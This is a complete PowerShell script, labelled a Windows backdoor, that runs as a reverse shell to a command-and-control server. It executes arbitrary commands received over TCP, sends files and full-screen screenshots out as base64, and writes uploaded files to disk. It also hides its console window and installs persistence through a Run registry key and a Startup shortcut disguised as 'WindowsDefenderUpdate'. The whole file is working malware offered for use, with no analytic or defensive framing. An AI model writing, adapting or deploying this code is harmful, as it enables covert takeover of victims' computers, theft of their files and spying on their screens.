<#
.SYNOPSIS
    Windows Backdoor - PowerShell Implementation
    Full-featured reverse shell with persistence, file ops, and command execution.

.DESCRIPTION
    Connects to a C2 server and provides remote command execution, file transfer,
    persistence, system enumeration, and screenshot capabilities.

.PARAMETER Host
    C2 server hostname or IP address

.PARAMETER Port
    C2 server port

.PARAMETER ReconnectDelay
    Seconds between reconnection attempts (default: 5)

.EXAMPLE
    .\backdoor.ps1 -Host 192.168.1.100 -Port 4444
#>

param(
    [Parameter(Mandatory=$true)]
    [string]$Host,
    
    [Parameter(Mandatory=$true)]
    [int]$Port,
    
    [int]$ReconnectDelay = 5
)

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

class Backdoor {
    [string]$Host
    [int]$Port
    [int]$ReconnectDelay
    [System.Net.Sockets.TcpClient]$Client
    [System.IO.Stream]$Stream
    [bool]$Running = $true
    [string]$CurrentDir
    [string]$PersistName = "WindowsDefenderUpdate"
    [string]$ScriptPath

    Backdoor([string]$host, [int]$port, [int]$delay) {
        $this.Host = $host
        $this.Port = $port
        $this.ReconnectDelay = $delay
        $this.CurrentDir = Get-Location
        $this.ScriptPath = $MyInvocation.MyCommand.Definition
    }

    [bool] Connect() {
        try {
            $this.Client = New-Object System.Net.Sockets.TcpClient
            $this.Client.Connect($this.Host, $this.Port)
            $this.Stream = $this.Client.GetStream()
            $this.Client.ReceiveTimeout = -1
            $this.Client.SendTimeout = -1
            return $true
        }
        catch {
            $this.Log("Connection failed: $($_.Exception.Message)")
            return $false
        }
    }

    [void] Log([string]$msg) {
        Write-Host "[BACKDOOR] $msg" -ForegroundColor Gray
    }

    [void] Send([hashtable]$data) {
        try {
            $json = ($data | ConvertTo-Json -Compress -Depth 10) + "`n"
            $bytes = [System.Text.Encoding]::UTF8.GetBytes($json)
            $this.Stream.Write($bytes, 0, $bytes.Length)
        }
        catch {
            $this.Log("Send failed: $($_.Exception.Message)")
            throw
        }
    }

    [hashtable] Recv() {
        try {
            $buffer = New-Object System.Collections.Generic.List[byte]
            $byte = 0
            while ($byte -ne 10) {  # newline
                $byte = $this.Stream.ReadByte()
                if ($byte -eq -1) { return $null }
                $buffer.Add($byte)
            }
            $json = [System.Text.Encoding]::UTF8.GetString($buffer.ToArray()).Trim()
            return $json | ConvertFrom-Json -AsHashtable
        }
        catch {
            $this.Log("Recv failed: $($_.Exception.Message)")
            throw
        }
    }

    [hashtable] ExecuteCommand([string]$cmd) {
        try {
            $cmd = $cmd.Trim()
            
            if ($cmd -like "cd *") {
                $path = $cmd.Substring(3).Trim()
                if ($path -eq "~") { $path = $env:USERPROFILE }
                $path = [Environment]::ExpandEnvironmentVariables($path)
                Set-Location $path -ErrorAction Stop
                $this.CurrentDir = Get-Location
                return @{ output = "Changed directory to $($this.CurrentDir)"; cwd = $this.CurrentDir }
            }
            
            if ($cmd -in @("pwd", "cwd")) {
                return @{ output = $this.CurrentDir; cwd = $this.CurrentDir }
            }
            
            if ($cmd -like "download *") {
                return $this.HandleDownload($cmd.Substring(9).Trim())
            }
            
            if ($cmd -like "upload *") {
                return $this.HandleUpload($cmd.Substring(7).Trim())
            }
            
            if ($cmd -eq "persist") {
                return $this.InstallPersistence()
            }
            
            if ($cmd -eq "unpersist") {
                return $this.RemovePersistence()
            }
            
            if ($cmd -eq "sysinfo") {
                return $this.GetSysInfo()
            }
            
            if ($cmd -eq "screenshot") {
                return $this.TakeScreenshot()
            }
            
            if ($cmd -like "shell *") {
                return $this.RunShell($cmd.Substring(6).Trim())
            }
            
            if ($cmd -eq "exit") {
                $this.Running = $false
                return @{ output = "Exiting..."; exit = $true }
            }
            
            $result = Invoke-Expression $cmd 2>&1 | Out-String
            return @{ output = ($result.Trim() -replace '\r?\n$', '') -or "[No output]"; cwd = $this.CurrentDir }
        }
        catch {
            return @{ output = "[Error] $($_.Exception.Message)"; cwd = $this.CurrentDir }
        }
    }

    [hashtable] RunShell([string]$cmd) {
        try {
            $result = powershell.exe -Command $cmd 2>&1 | Out-String
            return @{ output = ($result.Trim() -replace '\r?\n$', '') -or "[No output]"; cwd = $this.CurrentDir }
        }
        catch {
            return @{ output = "[Error] $($_.Exception.Message)"; cwd = $this.CurrentDir }
        }
    }

    [hashtable] HandleDownload([string]$filepath) {
        try {
            $path = Resolve-Path $filepath -ErrorAction Stop
            if (-not (Test-Path $path -PathType Leaf)) {
                return @{ output = "[Error] File not found: $filepath"; cwd = $this.CurrentDir }
            }
            
            $bytes = [System.IO.File]::ReadAllBytes($path)
            $b64 = [Convert]::ToBase64String($bytes)
            
            return @{
                output = "[Download] $filepath ($($bytes.Length) bytes)"
                file = @{ name = (Split-Path $path -Leaf); data = $b64; size = $bytes.Length }
                cwd = $this.CurrentDir
            }
        }
        catch {
            return @{ output = "[Error] $($_.Exception.Message)"; cwd = $this.CurrentDir }
        }
    }

    [hashtable] HandleUpload([string]$args) {
        try {
            $parts = $args.Split(" ", 2)
            if ($parts.Count -ne 2) {
                return @{ output = "[Error] Usage: upload <destination> <base64_data>"; cwd = $this.CurrentDir }
            }
            
            $dest = $parts[0]
            $b64 = $parts[1]
            $bytes = [Convert]::FromBase64String($b64)
            $path = [System.IO.Path]::GetFullPath($dest)
            $dir = Split-Path $path -Parent
            if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
            
            [System.IO.File]::WriteAllBytes($path, $bytes)
            return @{ output = "[Upload] Written $($bytes.Length) bytes to $dest"; cwd = $this.CurrentDir }
        }
        catch {
            return @{ output = "[Error] $($_.Exception.Message)"; cwd = $this.CurrentDir }
        }
    }

    [hashtable] InstallPersistence() {
        try {
            if ($this.ScriptPath -notlike "*.exe") {
                return @{ output = "[Error] Persistence requires compiled executable"; cwd = $this.CurrentDir }
            }
            
            $regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
            Set-ItemProperty -Path $regPath -Name $this.PersistName -Value $this.ScriptPath -Force
            
            $startup = Join-Path $env:APPDATA "Microsoft\Windows\Start Menu\Programs\Startup"
            if (-not (Test-Path $startup)) { New-Item -ItemType Directory -Path $startup -Force | Out-Null }
            
            $shortcut = Join-Path $startup "$($this.PersistName).lnk"
            $shell = New-Object -ComObject WScript.Shell
            $sc = $shell.CreateShortcut($shortcut)
            $sc.TargetPath = $this.ScriptPath
            $sc.WorkingDirectory = Split-Path $this.ScriptPath -Parent
            $sc.Save()
            
            return @{ output = "[Persistence] Installed via Run key and Startup folder"; cwd = $this.CurrentDir }
        }
        catch {
            return @{ output = "[Error] $($_.Exception.Message)"; cwd = $this.CurrentDir }
        }
    }

    [hashtable] RemovePersistence() {
        try {
            $regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
            Remove-ItemProperty -Path $regPath -Name $this.PersistName -ErrorAction SilentlyContinue
            
            $shortcut = Join-Path $env:APPDATA "Microsoft\Windows\Start Menu\Programs\Startup\$($this.PersistName).lnk"
            if (Test-Path $shortcut) { Remove-Item $shortcut -Force }
            
            return @{ output = "[Persistence] Removed"; cwd = $this.CurrentDir }
        }
        catch {
            return @{ output = "[Error] $($_.Exception.Message)"; cwd = $this.CurrentDir }
        }
    }

    [hashtable] GetSysInfo() {
        $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
        
        $info = @{
            platform = [Environment]::OSVersion.Version.ToString()
            system = "Windows"
            release = [Environment]::OSVersion.Version.Major.ToString() + "." + [Environment]::OSVersion.Version.Minor.ToString()
            version = [Environment]::OSVersion.Version.Build.ToString()
            machine = [Environment]::GetEnvironmentVariable("PROCESSOR_ARCHITECTURE")
            processor = (Get-CimInstance Win32_Processor).Name
            hostname = [Environment]::MachineName
            username = [Environment]::UserName
            cwd = $this.CurrentDir
            pid = $PID
            is_admin = $isAdmin
            powershell = $PSVersionTable.PSVersion.ToString()
        }
        return @{ output = ($info | ConvertTo-Json -Depth 5); cwd = $this.CurrentDir }
    }

    [hashtable] TakeScreenshot() {
        try {
            Add-Type -AssemblyName System.Windows.Forms
            Add-Type -AssemblyName System.Drawing
            
            $bounds = [System.Windows.Forms.Screen]::AllScreens | ForEach-Object { $_.Bounds }
            $width = ($bounds | Measure-Object -Property Right -Maximum).Maximum
            $height = ($bounds | Measure-Object -Property Bottom -Maximum).Maximum
            
            $bitmap = New-Object System.Drawing.Bitmap $width, $height
            $graphics = [System.Drawing.Graphics]::FromImage($bitmap)
            $graphics.CopyFromScreen(0, 0, 0, 0, $bitmap.Size)
            
            $ms = New-Object System.IO.MemoryStream
            $bitmap.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
            $bytes = $ms.ToArray()
            $b64 = [Convert]::ToBase64String($bytes)
            
            $graphics.Dispose()
            $bitmap.Dispose()
            $ms.Dispose()
            
            return @{
                output = "[Screenshot] Captured"
                file = @{ name = "screenshot.png"; data = $b64; size = $bytes.Length }
                cwd = $this.CurrentDir
            }
        }
        catch {
            return @{ output = "[Error] $($_.Exception.Message)"; cwd = $this.CurrentDir }
        }
    }

    [void] HideConsole() {
        if ($PSVersionTable.PSEdition -eq 'Core') { return }
        $hwnd = (Get-Process -Id $PID).MainWindowHandle
        if ($hwnd -ne 0) {
            Add-Type -Name Window -Namespace Utils -MemberDefinition @"
            [DllImport("user32.dll")]
            public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
"@
            [Utils.Window]::ShowWindow($hwnd, 0) | Out-Null
        }
    }

    [void] Run() {
        $this.Running = $true
        $this.HideConsole()
        
        while ($this.Running) {
            if (-not $this.Connect()) {
                Start-Sleep -Seconds $this.ReconnectDelay
                continue
            }
            
            $this.Log("Connected to $($this.Host):$($this.Port)")
            $this.Send(@{ type = "init"; cwd = $this.CurrentDir; pid = $PID })
            
            try {
                while ($this.Running) {
                    $cmdData = $this.Recv()
                    if ($null -eq $cmdData) { break }
                    
                    $cmd = $cmdData.cmd
                    if ([string]::IsNullOrWhiteSpace($cmd)) { continue }
                    
                    $result = $this.ExecuteCommand($cmd)
                    $this.Send(@{ type = "result" } + $result)
                    
                    if ($result.exit) { break }
                }
            }
            catch {
                $this.Log("Connection error: $($_.Exception.Message)")
            }
            finally {
                try { $this.Stream.Close(); $this.Client.Close() } catch {}
                $this.Stream = $null
                $this.Client = $null
            }
            
            if ($this.Running) {
                Start-Sleep -Seconds $this.ReconnectDelay
            }
        }
    }
}

# Entry point
$backdoor = [Backdoor]::new($Host, $Port, $ReconnectDelay)
$backdoor.Run()